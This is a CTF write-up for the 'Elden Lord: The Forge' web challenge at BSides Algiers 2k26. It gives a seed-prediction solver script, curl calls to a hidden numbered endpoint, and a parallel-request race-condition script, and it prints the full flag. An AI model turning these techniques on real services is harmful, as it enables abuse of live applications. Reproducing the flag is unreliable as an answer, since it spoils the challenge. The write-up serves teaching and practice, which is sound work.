---
title: "Three bugs for three fragments | BSides Algiers 2k26 The Forge writeup"
summary: "A challenge about collecting three fragments from a site with no source given. A record of exploiting three bugs in turn: predicting a mini-game from its seed, a dialogue line with a number not shown in the choices, and a race condition from simultaneous strikes, then assembling the flag."
comment: "Finding three holes in a row with no files handed out is a bit like a real assessment. The race condition piece gave me the most trouble."
---

A writeup of "Elden Lord: The Forge", a web challenge from BSides Algiers 2k26 CTF. The flag is split into three fragments, and each fragment needs a different bug (a predictable game, a hidden number, a race condition).

> Arise now, ye Tarnished, ye dead who yet live. Win the iron too great to be called a sword in Caelid,
> wring a thief's forgotten oath from his silence, and fell the Fell Omen at Stormveil's gate.
> Forge the three fragments into one.

- Target: `https://web-elden-lord.challenges.bsides.shellmates.club`
- Files: none (a black-box server examined from the outside)
- Tags: web, client-side-trust, deterministic-replay, hidden-endpoint, race-condition
- Flag: `shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}`

The flag is split into three fragments, and the server only returns the fragments. Join the three with `_` and wrap them in `shellmates{}`.

## First look

The top page is a login screen. The response headers reveal the stack.

```
Server: EldenPortalProxy
X-Powered-By: Express
```

There is a custom proxy in front of Express (a Node.js web framework). After registering (`POST /register`) and logging in, you land on a map (`/home`). The map page embeds your current progress as JSON.

```
{"stage":"humanoid","at":"origin","to":"origin","revealed":"none","humanoid":true,"trapped":false,"sword":false}
```

The profile (`/profile`) has a "Fragments of the Forge" section that lists where the three fragments come from.

| No. | Source |
|---|---|
| I | The carriage in Caelid |
| II | Patches, keeping an oath |
| III | The note, opened on Margit at Stormveil (opens when you defeat Margit) |

I read the scripts the pages load, one by one, and listed the API.

| Route | Purpose |
|---|---|
| `POST /api/prologue/complete` | Finish the prologue (required to go further) |
| `GET /api/patches/menu`, `GET /api/patches/line/<number>` | Patches' choices and lines |
| `POST /api/caelid/begin`, `POST /api/caelid/finish` | Start the Caelid mini-game and submit the result |
| `POST /api/roundtable/redeem` | Say a fragment's words and receive an item |
| `POST /api/hewg/hone` | Hone the sword |
| `POST /api/margit/provoke`, `POST /api/margit/strike` | Fight Margit |
| `POST /api/filter` | Filter the shop items (not used here) |

The order is a single path: prologue → sword in Caelid (fragment I) → stone from Patches' oath (fragment II) → Hewg hones the sword → Margit (fragment III).

## The bugs

Each fragment has its own bug.

1. **Caelid: the server gives out the game's random seed in advance.** The server replays the submitted input record itself to decide win or loss, so the result cannot be forged. But the whole game logic is in `/game/caelid-sim.js`, and the randomness depends only on the seed. Once you receive the seed, you know locally exactly when and from which side every enemy will come.
2. **Patches: lines not shown in the choices can be fetched directly by number.** Lines are fetched one at a time from `/api/patches/line/<number>`, and numbers that never appear as on-screen choices are returned as well.
3. **Margit: the check "may you strike?" and the step "reduce HP" are not tied together (a race condition).** Requests that arrive at the same time all pass the check.

## Attack

### 0. Setup

After registering and logging in, finish the prologue. Without this you stay "HUMANOID" and cannot go further.

```
$ curl -b jar -H 'Content-Type: application/json' -d '{}' $U/api/prologue/complete
{"type":"TARNISHED","changed":true}
```

### 1. Fragment I — clear the Caelid mini-game by predicting it

The top of `/game/caelid-sim.js` explains how it works.

```js
// This file is the whole game *logic*. The browser runs it to play; the server
// runs the very same file to replay a submitted run and decide whether the
// Greatsword is earned. The client only ever sends the buttons it held on each
// tick; the outcome is recomputed server-side from a seed the server chose.
```

The game runs at 60 ticks per second, and records and sends the buttons held on each tick. The start response contains the seed.

```
begin { runId: 'a316ccc57e903c3baaaeeea717d9d39f', seed: 3438015468, tickHz: 60 }
```

I loaded the same file in local Node.js and built the same state with `createSim(seed)`. The simulation state contains the current attack (`s.atk`) as is. "Which side and when it will hit", which you are supposed to tell apart by sound, can be read as numbers.

I worked out the button timings backward from the checks.

- **Hunt**: a dodge works from tick 2 to tick 14 after the roll starts (`IF0: 2, IF1: 14`). Pressing dodge 9 ticks before the hit puts the hit exactly at tick 8. The direction comes from `needed()` (away from dogs, toward crows). Each successful dodge moves you to the next section, so there is no need to run. Dodge 8 times and you reach the chest.
- **Chest**: press the open button 18 times within 160 ticks (`CHEST_T: 160, MASH_NEED: 18`). Only "the moment of pressing" counts, so alternate press and release every other tick.
- **Final**: you win if you strike when 8 to 26 ticks remain before the hit (`STRIKE_LATE: 8, STRIKE_EARLY: 26`). Strike with 15 ticks left.

```js
const s = G.createSim(b.seed);
while (s.status === 'play') {
  let inp = 0;
  const a = s.atk;
  if (s.phase === 'hunt') {
    if (a && a.t === a.strike - 9) {
      const want = G.needed(a.kind, a.side);
      inp = G.IN.DODGE | (want < 0 ? G.IN.LEFT : G.IN.RIGHT);
    }
  } else if (s.phase === 'chest') {
    inp = (s.tick % 2) ? G.IN.ACT : 0;
  } else if (s.phase === 'final') {
    if (a && a.swing < 0 && a.t + 1 === a.strike - 15) inp = G.IN.ACT;
  }
  inputs.push(inp);
  G.step(s, inp);
}
```

The submission includes the input record (packed with `encodeInputs`) and a hash of the final state (`stateHash`). I used the functions from the same file for both.

```
sim won null 2079 hp 100
200 {"ok":true,"ticks":2079,"hp":100,"firstTime":true,"fragment":1,"words":"dr4g0n_sl4y3r"}
```

Fragment I is `dr4g0n_sl4y3r`. Saying it at the Roundtable gives you the sword.

```
$ curl -b jar -H 'Content-Type: application/json' -d '{"code":"dr4g0n_sl4y3r"}' $U/api/roundtable/redeem
{"ok":true,"item":"Greatsword","again":false,"text":"The Twin Maiden Husks bow. The Greatsword is brought from the carriage, and laid in thy keeping."}
```

### 2. Fragment II — Patches' "forgotten oath"

`/js/murkwater.js` has a table of line numbers.

```js
// Patches' words live on the server: the cave asks for them one at a time, by number.
const line = (id) => api(`/api/patches/line/${id}`);
const L = { greet: 1, who: 2, omen: 3, chest: 4, wares: 5, leave: 6, trap: 8, strange: 9, broke: 10, returned: 11 };
```

Of 1 to 11, **only 7 is missing**. Fetching 0 to 13 in order, only line 7 was different: it returned the oath story and three questions (0, 12 and 13 returned `Patches only shrugs.`).

```
[7] {"id":7,"speaker":"Patches","text":"...Thou heardst that, didst thou? Fine. I'll tell it once, and never again. (snip) So I'll ask thee three things. Answer true, or thou'lt get nothing from me but my company.",
"questions":[
 "The woman who lifted thee out of the mire, beneath the hanging tree. What name did she give thee?",
 "The mercenaries carried a name of thee to every battlefield. A blade as black as thy temper. What do they call thee?",
 "The knight's house had a saying. He whispered it to the very end. 'Thou who art born of death, art...' Finish it."]}
```

How I found the answers:

| Question | Answer | How I found it |
|---|---|---|
| The name given by the woman who lifted you out beneath the hanging tree | `Guts` | The prologue subtitles (`/video/prologue.vtt`) tell the story of "a child born from the corpse of a hanged woman, raised by mercenaries, and sold by his foster father", which is exactly the backstory of Guts, the hero of the manga *Berserk*. The challenge text's "iron too great to be called a sword" is also a phrase from the same work, and the map script references an image named `guts.png` |
| The name mercenaries spread across battlefields (a blade as black as your temper) | `Black Swordsman` | Also Guts's epithet, "the Black Swordsman" |
| The rest of the knight's house saying | `chosen` | Written right in the subtitles: `Thou who art born of death, art chosen.` |

No script said where to send the answers. `/api/patches/oath`, `/answer` and `/swear` did not exist (`Cannot POST`). A **POST to the same line 7 route**, with an array named `answers`, worked.

```
$ curl -b jar -H 'Content-Type: application/json' \
    -d '{"answers":["Guts","Black Swordsman","chosen"]}' $U/api/patches/line/7
{"id":7,"speaker":"Patches","ok":true,"fragment":2,"words":"b0rn_ch0s3n","text":"...Well. I'll be damned. 'Tis thee. And that slab on thy back. (snip)"}
```

Fragment II is `b0rn_ch0s3n`. With it you get the stone, and Hewg hones the sword. Honing opens the Margit page (`/margit`).

```
$ curl ... -d '{"code":"b0rn_ch0s3n"}' $U/api/roundtable/redeem
{"ok":true,"item":"Ancient Dragon Smithing Stone","again":false,"text":"(snip)"}
$ curl ... -d '{}' $U/api/hewg/hone
{"ok":true,"honed":true,"text":"A dragon's stone. I've not struck one in an age... There. Plus twenty-five, (snip)"}
```

### 3. Fragment III — defeat Margit with simultaneous strikes

Margit has 500 HP. `provoke` opens his guard, and one `strike` lands. Provoking again restores his HP to full, so pressing one at a time can never defeat him.

The top of `/js/margit.js` gives the answer.

```js
// His guard yields only to blows that land FASTER than one opening
// should allow: the stagger is checked, then the blade bites, and nothing binds the two.
// Strike him in parallel and every blow in that one breath lands.
```

There is a gap between checking "is the guard open?" and "reduce HP and close the guard", and every request that arrives in that gap passes the check. This kind of bug is called a race condition.

To make the requests arrive at the same time, I opened 12 connections first, sent one provoke, and then sent `strike` on all 12 at once.

```python
conns = [http.client.HTTPSConnection(HOST, context=ssl.create_default_context()) for _ in range(N)]
for c in conns: c.connect()                     # connect first (removes differences in connection time)
print('provoke', post(conns[0], '/api/margit/provoke'))
gate = threading.Barrier(N); out = [None] * N
def w(i):
    gate.wait(); out[i] = post(conns[i], '/api/margit/strike')   # send all at once after everyone is ready
```

## Result

```
provoke {"ok":true,"hp":500,"max":500,"staggered":true,"text":"Thou feignest a stumble. The Fell Omen over-reaches, his guard flung wide — NOW."}
{"ok":true,"hp":320,"text":"The honed blade bites deep. The Fell Omen reels — and slams his guard shut."}
{"ok":true,"hp":140,"text":"The honed blade bites deep. The Fell Omen reels — and slams his guard shut."}
{"ok":true,"done":true,"won":true,"hp":0,"fragment":3,"words":"f3ll_0m3n","text":"Whoever bears this sword, know that it was not forged for thee alone. The last of what was promised is written here: the note, gone sticky and red, falls open in thy hand."}
(8 more identical responses; 1 connection was dropped with no response)
```

Each hit does 180 damage (500 → 320 → 140 → 0). Three hits are enough to defeat him, and 11 got through. Fragment III is `f3ll_0m3n`.

The profile section shows the three in the order I, II, III.

```
I    dr4g0n_sl4y3r   The carriage in Caelid
II   b0rn_ch0s3n     Patches, keeping an oath
III  f3ll_0m3n       The note, opened on Margit at Stormveil
```

I joined them in this order with `_` and submitted `shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}`. It was correct on the first try.

## Pitfalls

- **Caelid rejects submissions that are too fast.** The computation finishes instantly, and submitting right away returned `{"ok":false,"error":"Time ran too fast in Caelid. The grace does not answer haste."}`. It checks the real time between start and submit. 2079 ticks is about 35 seconds, so I waited 45 seconds before submitting, and it passed.
- **Set `Content-Type: application/json` correctly when sending JSON.** I stored `-H Content-Type:application/json` in a shell variable and reused it, and it was passed as a single argument. The header broke, and the server returned `{"error":"Unauthorized"}`. It looks like the login expired, but the cause is the header.
- **The server never returns the complete flag.** The string `shellmates{` only appears in the profile input's placeholder (`shellmates{...}`). I found no explanation of how to join the fragments, so I joined them with `_` to match the `_` separators inside the fragments.
- This event sometimes hides fake flags with invisible characters. All three fragments appear both in the `words` field of the success responses and in normally visible page elements. I checked at the byte level that they contain only printable ASCII before using them.

## Takeaways

- A design where "the server recomputes the result" prevents forged results. But if it hands out the random seed in advance and the logic is public, it cannot stop a bot that predicts everything and plays perfectly. The real-time check can be beaten by just waiting.
- In an API that fetches items one by one by number, **a number missing from the table** marks a hidden item. Not shown on screen does not mean not fetchable.
- For a route you can read with GET, also try POST to the same route.
- With "check, then update" logic, sending requests at the same time can make all of them pass the check. Opening connections first and sending on a signal makes it more likely to hit.
- Read all the comments in client-side scripts first. Here, in two of the three parts, the comments described the bug outright.
